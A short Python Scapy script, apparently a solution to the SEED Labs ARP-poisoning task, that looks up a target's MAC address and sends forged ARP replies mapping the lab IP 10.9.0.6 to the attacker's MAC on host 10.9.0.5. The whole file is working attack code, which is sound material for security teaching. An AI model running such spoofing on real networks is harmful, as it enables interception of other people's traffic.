#!/usr/bin/env python3

import argparse

from scapy.all import ARP, Ether, get_if_hwaddr, sendp, srp


def discover_mac(interface: str, target_ip: str) -> str:
    answered, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip),
        iface=interface,
        timeout=2,
        verbose=False,
    )

    if not answered:
        raise RuntimeError(f"Impossible de découvrir la MAC de {target_ip}")

    return answered[0][1].hwsrc


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Task 1 SEED : empoisonnement ARP sur Host A"
    )
    parser.add_argument("--interface", default="eth0")
    parser.add_argument("--target-ip", default="10.9.0.5")
    parser.add_argument("--spoof-ip", default="10.9.0.6")
    parser.add_argument("--count", type=int, default=5)
    args = parser.parse_args()

    attacker_mac = get_if_hwaddr(args.interface)
    target_mac = discover_mac(args.interface, args.target_ip)

    packet = (
        Ether(src=attacker_mac, dst=target_mac)
        / ARP(
            op=2,
            hwsrc=attacker_mac,
            psrc=args.spoof_ip,
            hwdst=target_mac,
            pdst=args.target_ip,
        )
    )

    sendp(
        packet,
        iface=args.interface,
        count=args.count,
        inter=0.2,
        verbose=True,
    )

    print(f"MAC Host M ({args.interface}) : {attacker_mac}")
    print(f"MAC Host A ({args.target_ip}) : {target_mac}")
    print(
        f"{args.count} réponses ARP envoyées : "
        f"{args.spoof_ip} -> {attacker_mac} pour {args.target_ip}"
    )


if __name__ == "__main__":
    main()
